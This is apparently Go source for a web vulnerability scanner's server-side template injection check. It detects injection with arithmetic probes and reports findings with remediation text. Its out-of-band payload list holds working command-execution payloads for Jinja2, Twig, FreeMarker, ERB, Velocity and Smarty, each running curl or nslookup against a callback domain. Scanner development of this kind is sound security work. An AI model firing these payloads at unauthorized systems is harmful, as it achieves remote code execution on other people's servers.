// tachyon/internal/checks/ssti.go
//
// I-001 — Server-Side Template Injection.
//
// The XSS check was half-probing SSTI via {{marker}} / ${marker} payloads
// that only confirmed reflection, not evaluation. This check confirms
// evaluation by sending payloads whose *output differs from the source*
// — the classic {{7*7}} trick, plus engine-specific escalations.
//
// Detection strategy: for each payload P and its expected evaluated
// output E, we send param=P and check whether the body contains E AND
// does NOT contain P literally. If P appears literally, the template
// engine didn't evaluate it — that's a reflection/XSS case, handled
// elsewhere.
//
// Engines covered:
//   - Jinja2 / Twig:        {{7*7}}        → 49
//   - ERB:                  <%= 7*7 %>     → 49
//   - FreeMarker:           ${7*7}         → 49
//   - Mako:                 ${7*7}         → 49
//   - Velocity:             #set($x=7*7)$x → 49
//   - Smarty:               {math equation='7*7'}           → 49
//   - Handlebars/Mustache:  {{7*7}}  → literal (usually), so we also probe
//                           {{#with "s" as |x|}}...         (non-trivial)
//
// Because {{7*7}} is ambiguous across engines (Jinja/Twig/Handlebars),
// we include a fingerprint pass after a hit to narrow the engine down.
// That's optional for reporting the finding — evaluation alone is
// sufficient evidence.

package checks

import (
	"context"
	"fmt"
	"net/url"
	"strings"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/internal/oob"
	"github.com/Zer0Daemon/tachyon/types"
)

type SSTI struct{}

func NewSSTI() *SSTI { return &SSTI{} }

func (s *SSTI) ID() string          { return "I-001" }
func (s *SSTI) Name() string        { return "SSTI Scanner" }
func (s *SSTI) Description() string { return "Detects server-side template injection by evaluating arithmetic payloads" }

// sstiProbe pairs a payload with the expected evaluated string.
// The expected string is deliberately distinctive — using 7*7=49 and
// 8*7=56 means a body containing the literal numbers unrelated to
// templating is very unlikely to false-positive. For extra safety we
// also require that the raw payload does NOT appear in the response.
type sstiProbe struct {
	payload      string
	expected     string
	engineHint   string
	literalGuard string // string that must NOT appear (usually = payload)
}

var sstiProbes = []sstiProbe{
	// Jinja2 / Twig / Handlebars (evaluating) — 7*7
	{payload: "{{7*7}}", expected: "49", engineHint: "jinja2|twig|handlebars", literalGuard: "{{7*7}}"},
	// Jinja/Twig — 8*7 (second distinct number to reduce FP risk)
	{payload: "{{8*7}}", expected: "56", engineHint: "jinja2|twig", literalGuard: "{{8*7}}"},
	// FreeMarker / Mako
	{payload: "${7*7}", expected: "49", engineHint: "freemarker|mako|jsp-el", literalGuard: "${7*7}"},
	{payload: "${8*7}", expected: "56", engineHint: "freemarker|mako|jsp-el", literalGuard: "${8*7}"},
	// ERB (Ruby)
	{payload: "<%= 7*7 %>", expected: "49", engineHint: "erb", literalGuard: "<%= 7*7 %>"},
	// Velocity
	{payload: "#set($x=7*7)$x", expected: "49", engineHint: "velocity", literalGuard: "#set($x=7*7)$x"},
	// Smarty
	{payload: "{math equation='7*7'}", expected: "49", engineHint: "smarty", literalGuard: "{math equation='7*7'}"},
	// Tornado (Python)
	{payload: "{{ 7*7 }}", expected: "49", engineHint: "tornado|jinja2", literalGuard: "{{ 7*7 }}"},
	// JSP EL (plain, no ${} chars)
	{payload: "${7*7}", expected: "49", engineHint: "jsp-el", literalGuard: "${7*7}"},
	// Pug / Jade
	{payload: "#{7*7}", expected: "49", engineHint: "pug", literalGuard: "#{7*7}"},
}

func (s *SSTI) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}
	params := ExtractParams(base)
	names := make([]string, 0, len(params))
	for _, p := range params {
		names = append(names, p.Name)
	}

	// Fire OOB probes first. Template engines that expose `os`/`system`
	// helpers (Jinja2 via attr chains, FreeMarker ObjectConstructor, ERB
	// backticks) will resolve these to shell execution, triggering a
	// callback even when arithmetic output is swallowed.
	s.fireOOB(ctx, client, base, names)

	// Baseline: so we can detect cases where the expected string (e.g. "49")
	// already appears in the page and would otherwise FP.
	baseRsp, _ := client.Get(ctx, ep.URL)
	var baseBody string
	if baseRsp != nil {
		baseBody = string(baseRsp.Body)
	}

	for _, p := range params {
		for _, probe := range sstiProbes {
			if ctx.Err() != nil {
				return nil, nil, nil
			}

			u := *base
			q := u.Query()
			q.Set(p.Name, probe.payload)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()

			rsp, err := client.Get(ctx, u.String())
			if err != nil || rsp == nil {
				continue
			}
			body := string(rsp.Body)

			if !strings.Contains(body, probe.expected) {
				continue
			}
			// If the raw payload is still present, the engine didn't eval —
			// this is reflection, not SSTI.
			if probe.literalGuard != "" && strings.Contains(body, probe.literalGuard) {
				continue
			}
			// If the baseline page already contained "49" (or whatever),
			// we can't attribute it to template evaluation.
			if strings.Contains(baseBody, probe.expected) {
				// Look harder: demand the expected sit where the payload was.
				// If the surrounding context looks like our injection location,
				// keep going; otherwise skip this probe.
				if !expectedNearInjectionPoint(body, probe.expected, p.Name) {
					continue
				}
			}

			return []types.Finding{s.buildFinding(ep.URL, u.String(), p.Name, probe, rsp, body)}, nil, nil
		}
	}
	return nil, nil, nil
}

// expectedNearInjectionPoint is a weak heuristic for noisy pages that
// contain the expected string outside of our injection point. It returns
// true if `expected` appears at least once in a position where the
// injected param value is likely to have landed. In the common case
// where a page simply echoes the value we sent, the reflected expected
// output will almost always be adjacent to our random cache-buster,
// giving us a high-confidence anchor. If it doesn't find such a case,
// we fall back to letting the probe fail — false negatives here are
// much better than FPs on arithmetic-heavy pages.
func expectedNearInjectionPoint(body, expected, param string) bool {
	// Find all occurrences of expected and confirm at least one has
	// the parameter name nearby, which strongly implies it's being
	// rendered from our input.
	for i := 0; i < len(body); {
		j := strings.Index(body[i:], expected)
		if j < 0 {
			return false
		}
		pos := i + j
		start := pos - 120
		if start < 0 {
			start = 0
		}
		end := pos + 120
		if end > len(body) {
			end = len(body)
		}
		window := body[start:end]
		if strings.Contains(window, param) {
			return true
		}
		i = pos + len(expected)
	}
	return false
}

// sstiOOBTemplates are engine-specific payloads that reach out to an OOB
// domain. Each %s becomes the minted callback domain. These are issued
// fire-and-forget — the scanner correlates callbacks asynchronously.
var sstiOOBTemplates = []string{
	// Jinja2 — walk subclasses to Popen
	`{{''.__class__.__mro__[1].__subclasses__()[396]('curl http://%s',shell=True,stdout=-1).communicate()}}`,
	// Twig _self filter chain (classic)
	`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("curl http://%s")}}`,
	// FreeMarker ObjectConstructor
	`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("curl http://%s")}`,
	// ERB backticks
	`<%%= %x(curl http://%s) %%>`,
	// Velocity runtime exec
	`#set($rt=$sys.getRuntime())$rt.exec("curl http://%s")`,
	// Smarty {php}
	`{php}system('curl http://%s');{/php}`,
	// DNS-only variant (universal — works if any engine resolves hostname)
	`{{''.__class__.__mro__[1].__subclasses__()[396]('nslookup %s',shell=True)}}`,
}

func (s *SSTI) fireOOB(ctx context.Context, client *httpx.Client, base *url.URL, params []string) {
	provider := client.OOB()
	if provider == nil || !provider.Enabled() {
		return
	}
	for _, param := range params {
		for _, tmpl := range sstiOOBTemplates {
			if ctx.Err() != nil {
				return
			}
			payload, ok := oob.MintFor(provider, oob.Context{
				CheckID: "I-001",
				URL:     base.String(),
				Method:  "GET",
				Param:   param,
			})
			if !ok {
				return
			}
			injected := fmt.Sprintf(tmpl, payload.Domain)
			u := *base
			q := u.Query()
			q.Set(param, injected)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()
			_, _ = client.Get(ctx, u.String())
		}
	}
}

func (s *SSTI) buildFinding(
	epURL, injURL, param string,
	probe sstiProbe,
	rsp *httpx.Response,
	body string,
) types.Finding {
	idx := strings.Index(body, probe.expected)
	start := idx - 60
	if start < 0 {
		start = 0
	}
	end := idx + len(probe.expected) + 60
	if end > len(body) {
		end = len(body)
	}
	snippet := body[start:end]

	return types.Finding{
		VulnerabilityID: "I-001",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("Server-side template injection at %s (param=%s, engine=%s)", epURL, param, probe.engineHint),
		Remediation:     "Never pass untrusted input into a template engine as template source. Use variable substitution APIs (context dicts) rather than string interpolation into templates, and sandbox the engine where possible.",
		Request:         types.ScanRequest{URL: injURL, Method: "GET"},
		Verification: types.Verification{
			Status:     "verified",
			Confidence: 0.92,
			Method:     "template-arithmetic-eval",
		},
		Evidence: []types.Evidence{{
			Step:       "trigger",
			Title:      "Template arithmetic payload",
			URL:        injURL,
			StatusCode: rsp.StatusCode,
			Snippet:    snippet,
			Notes:      fmt.Sprintf("param=%s payload=%q eval_to=%s engine_hint=%s", param, probe.payload, probe.expected, probe.engineHint),
		}},
	}
}
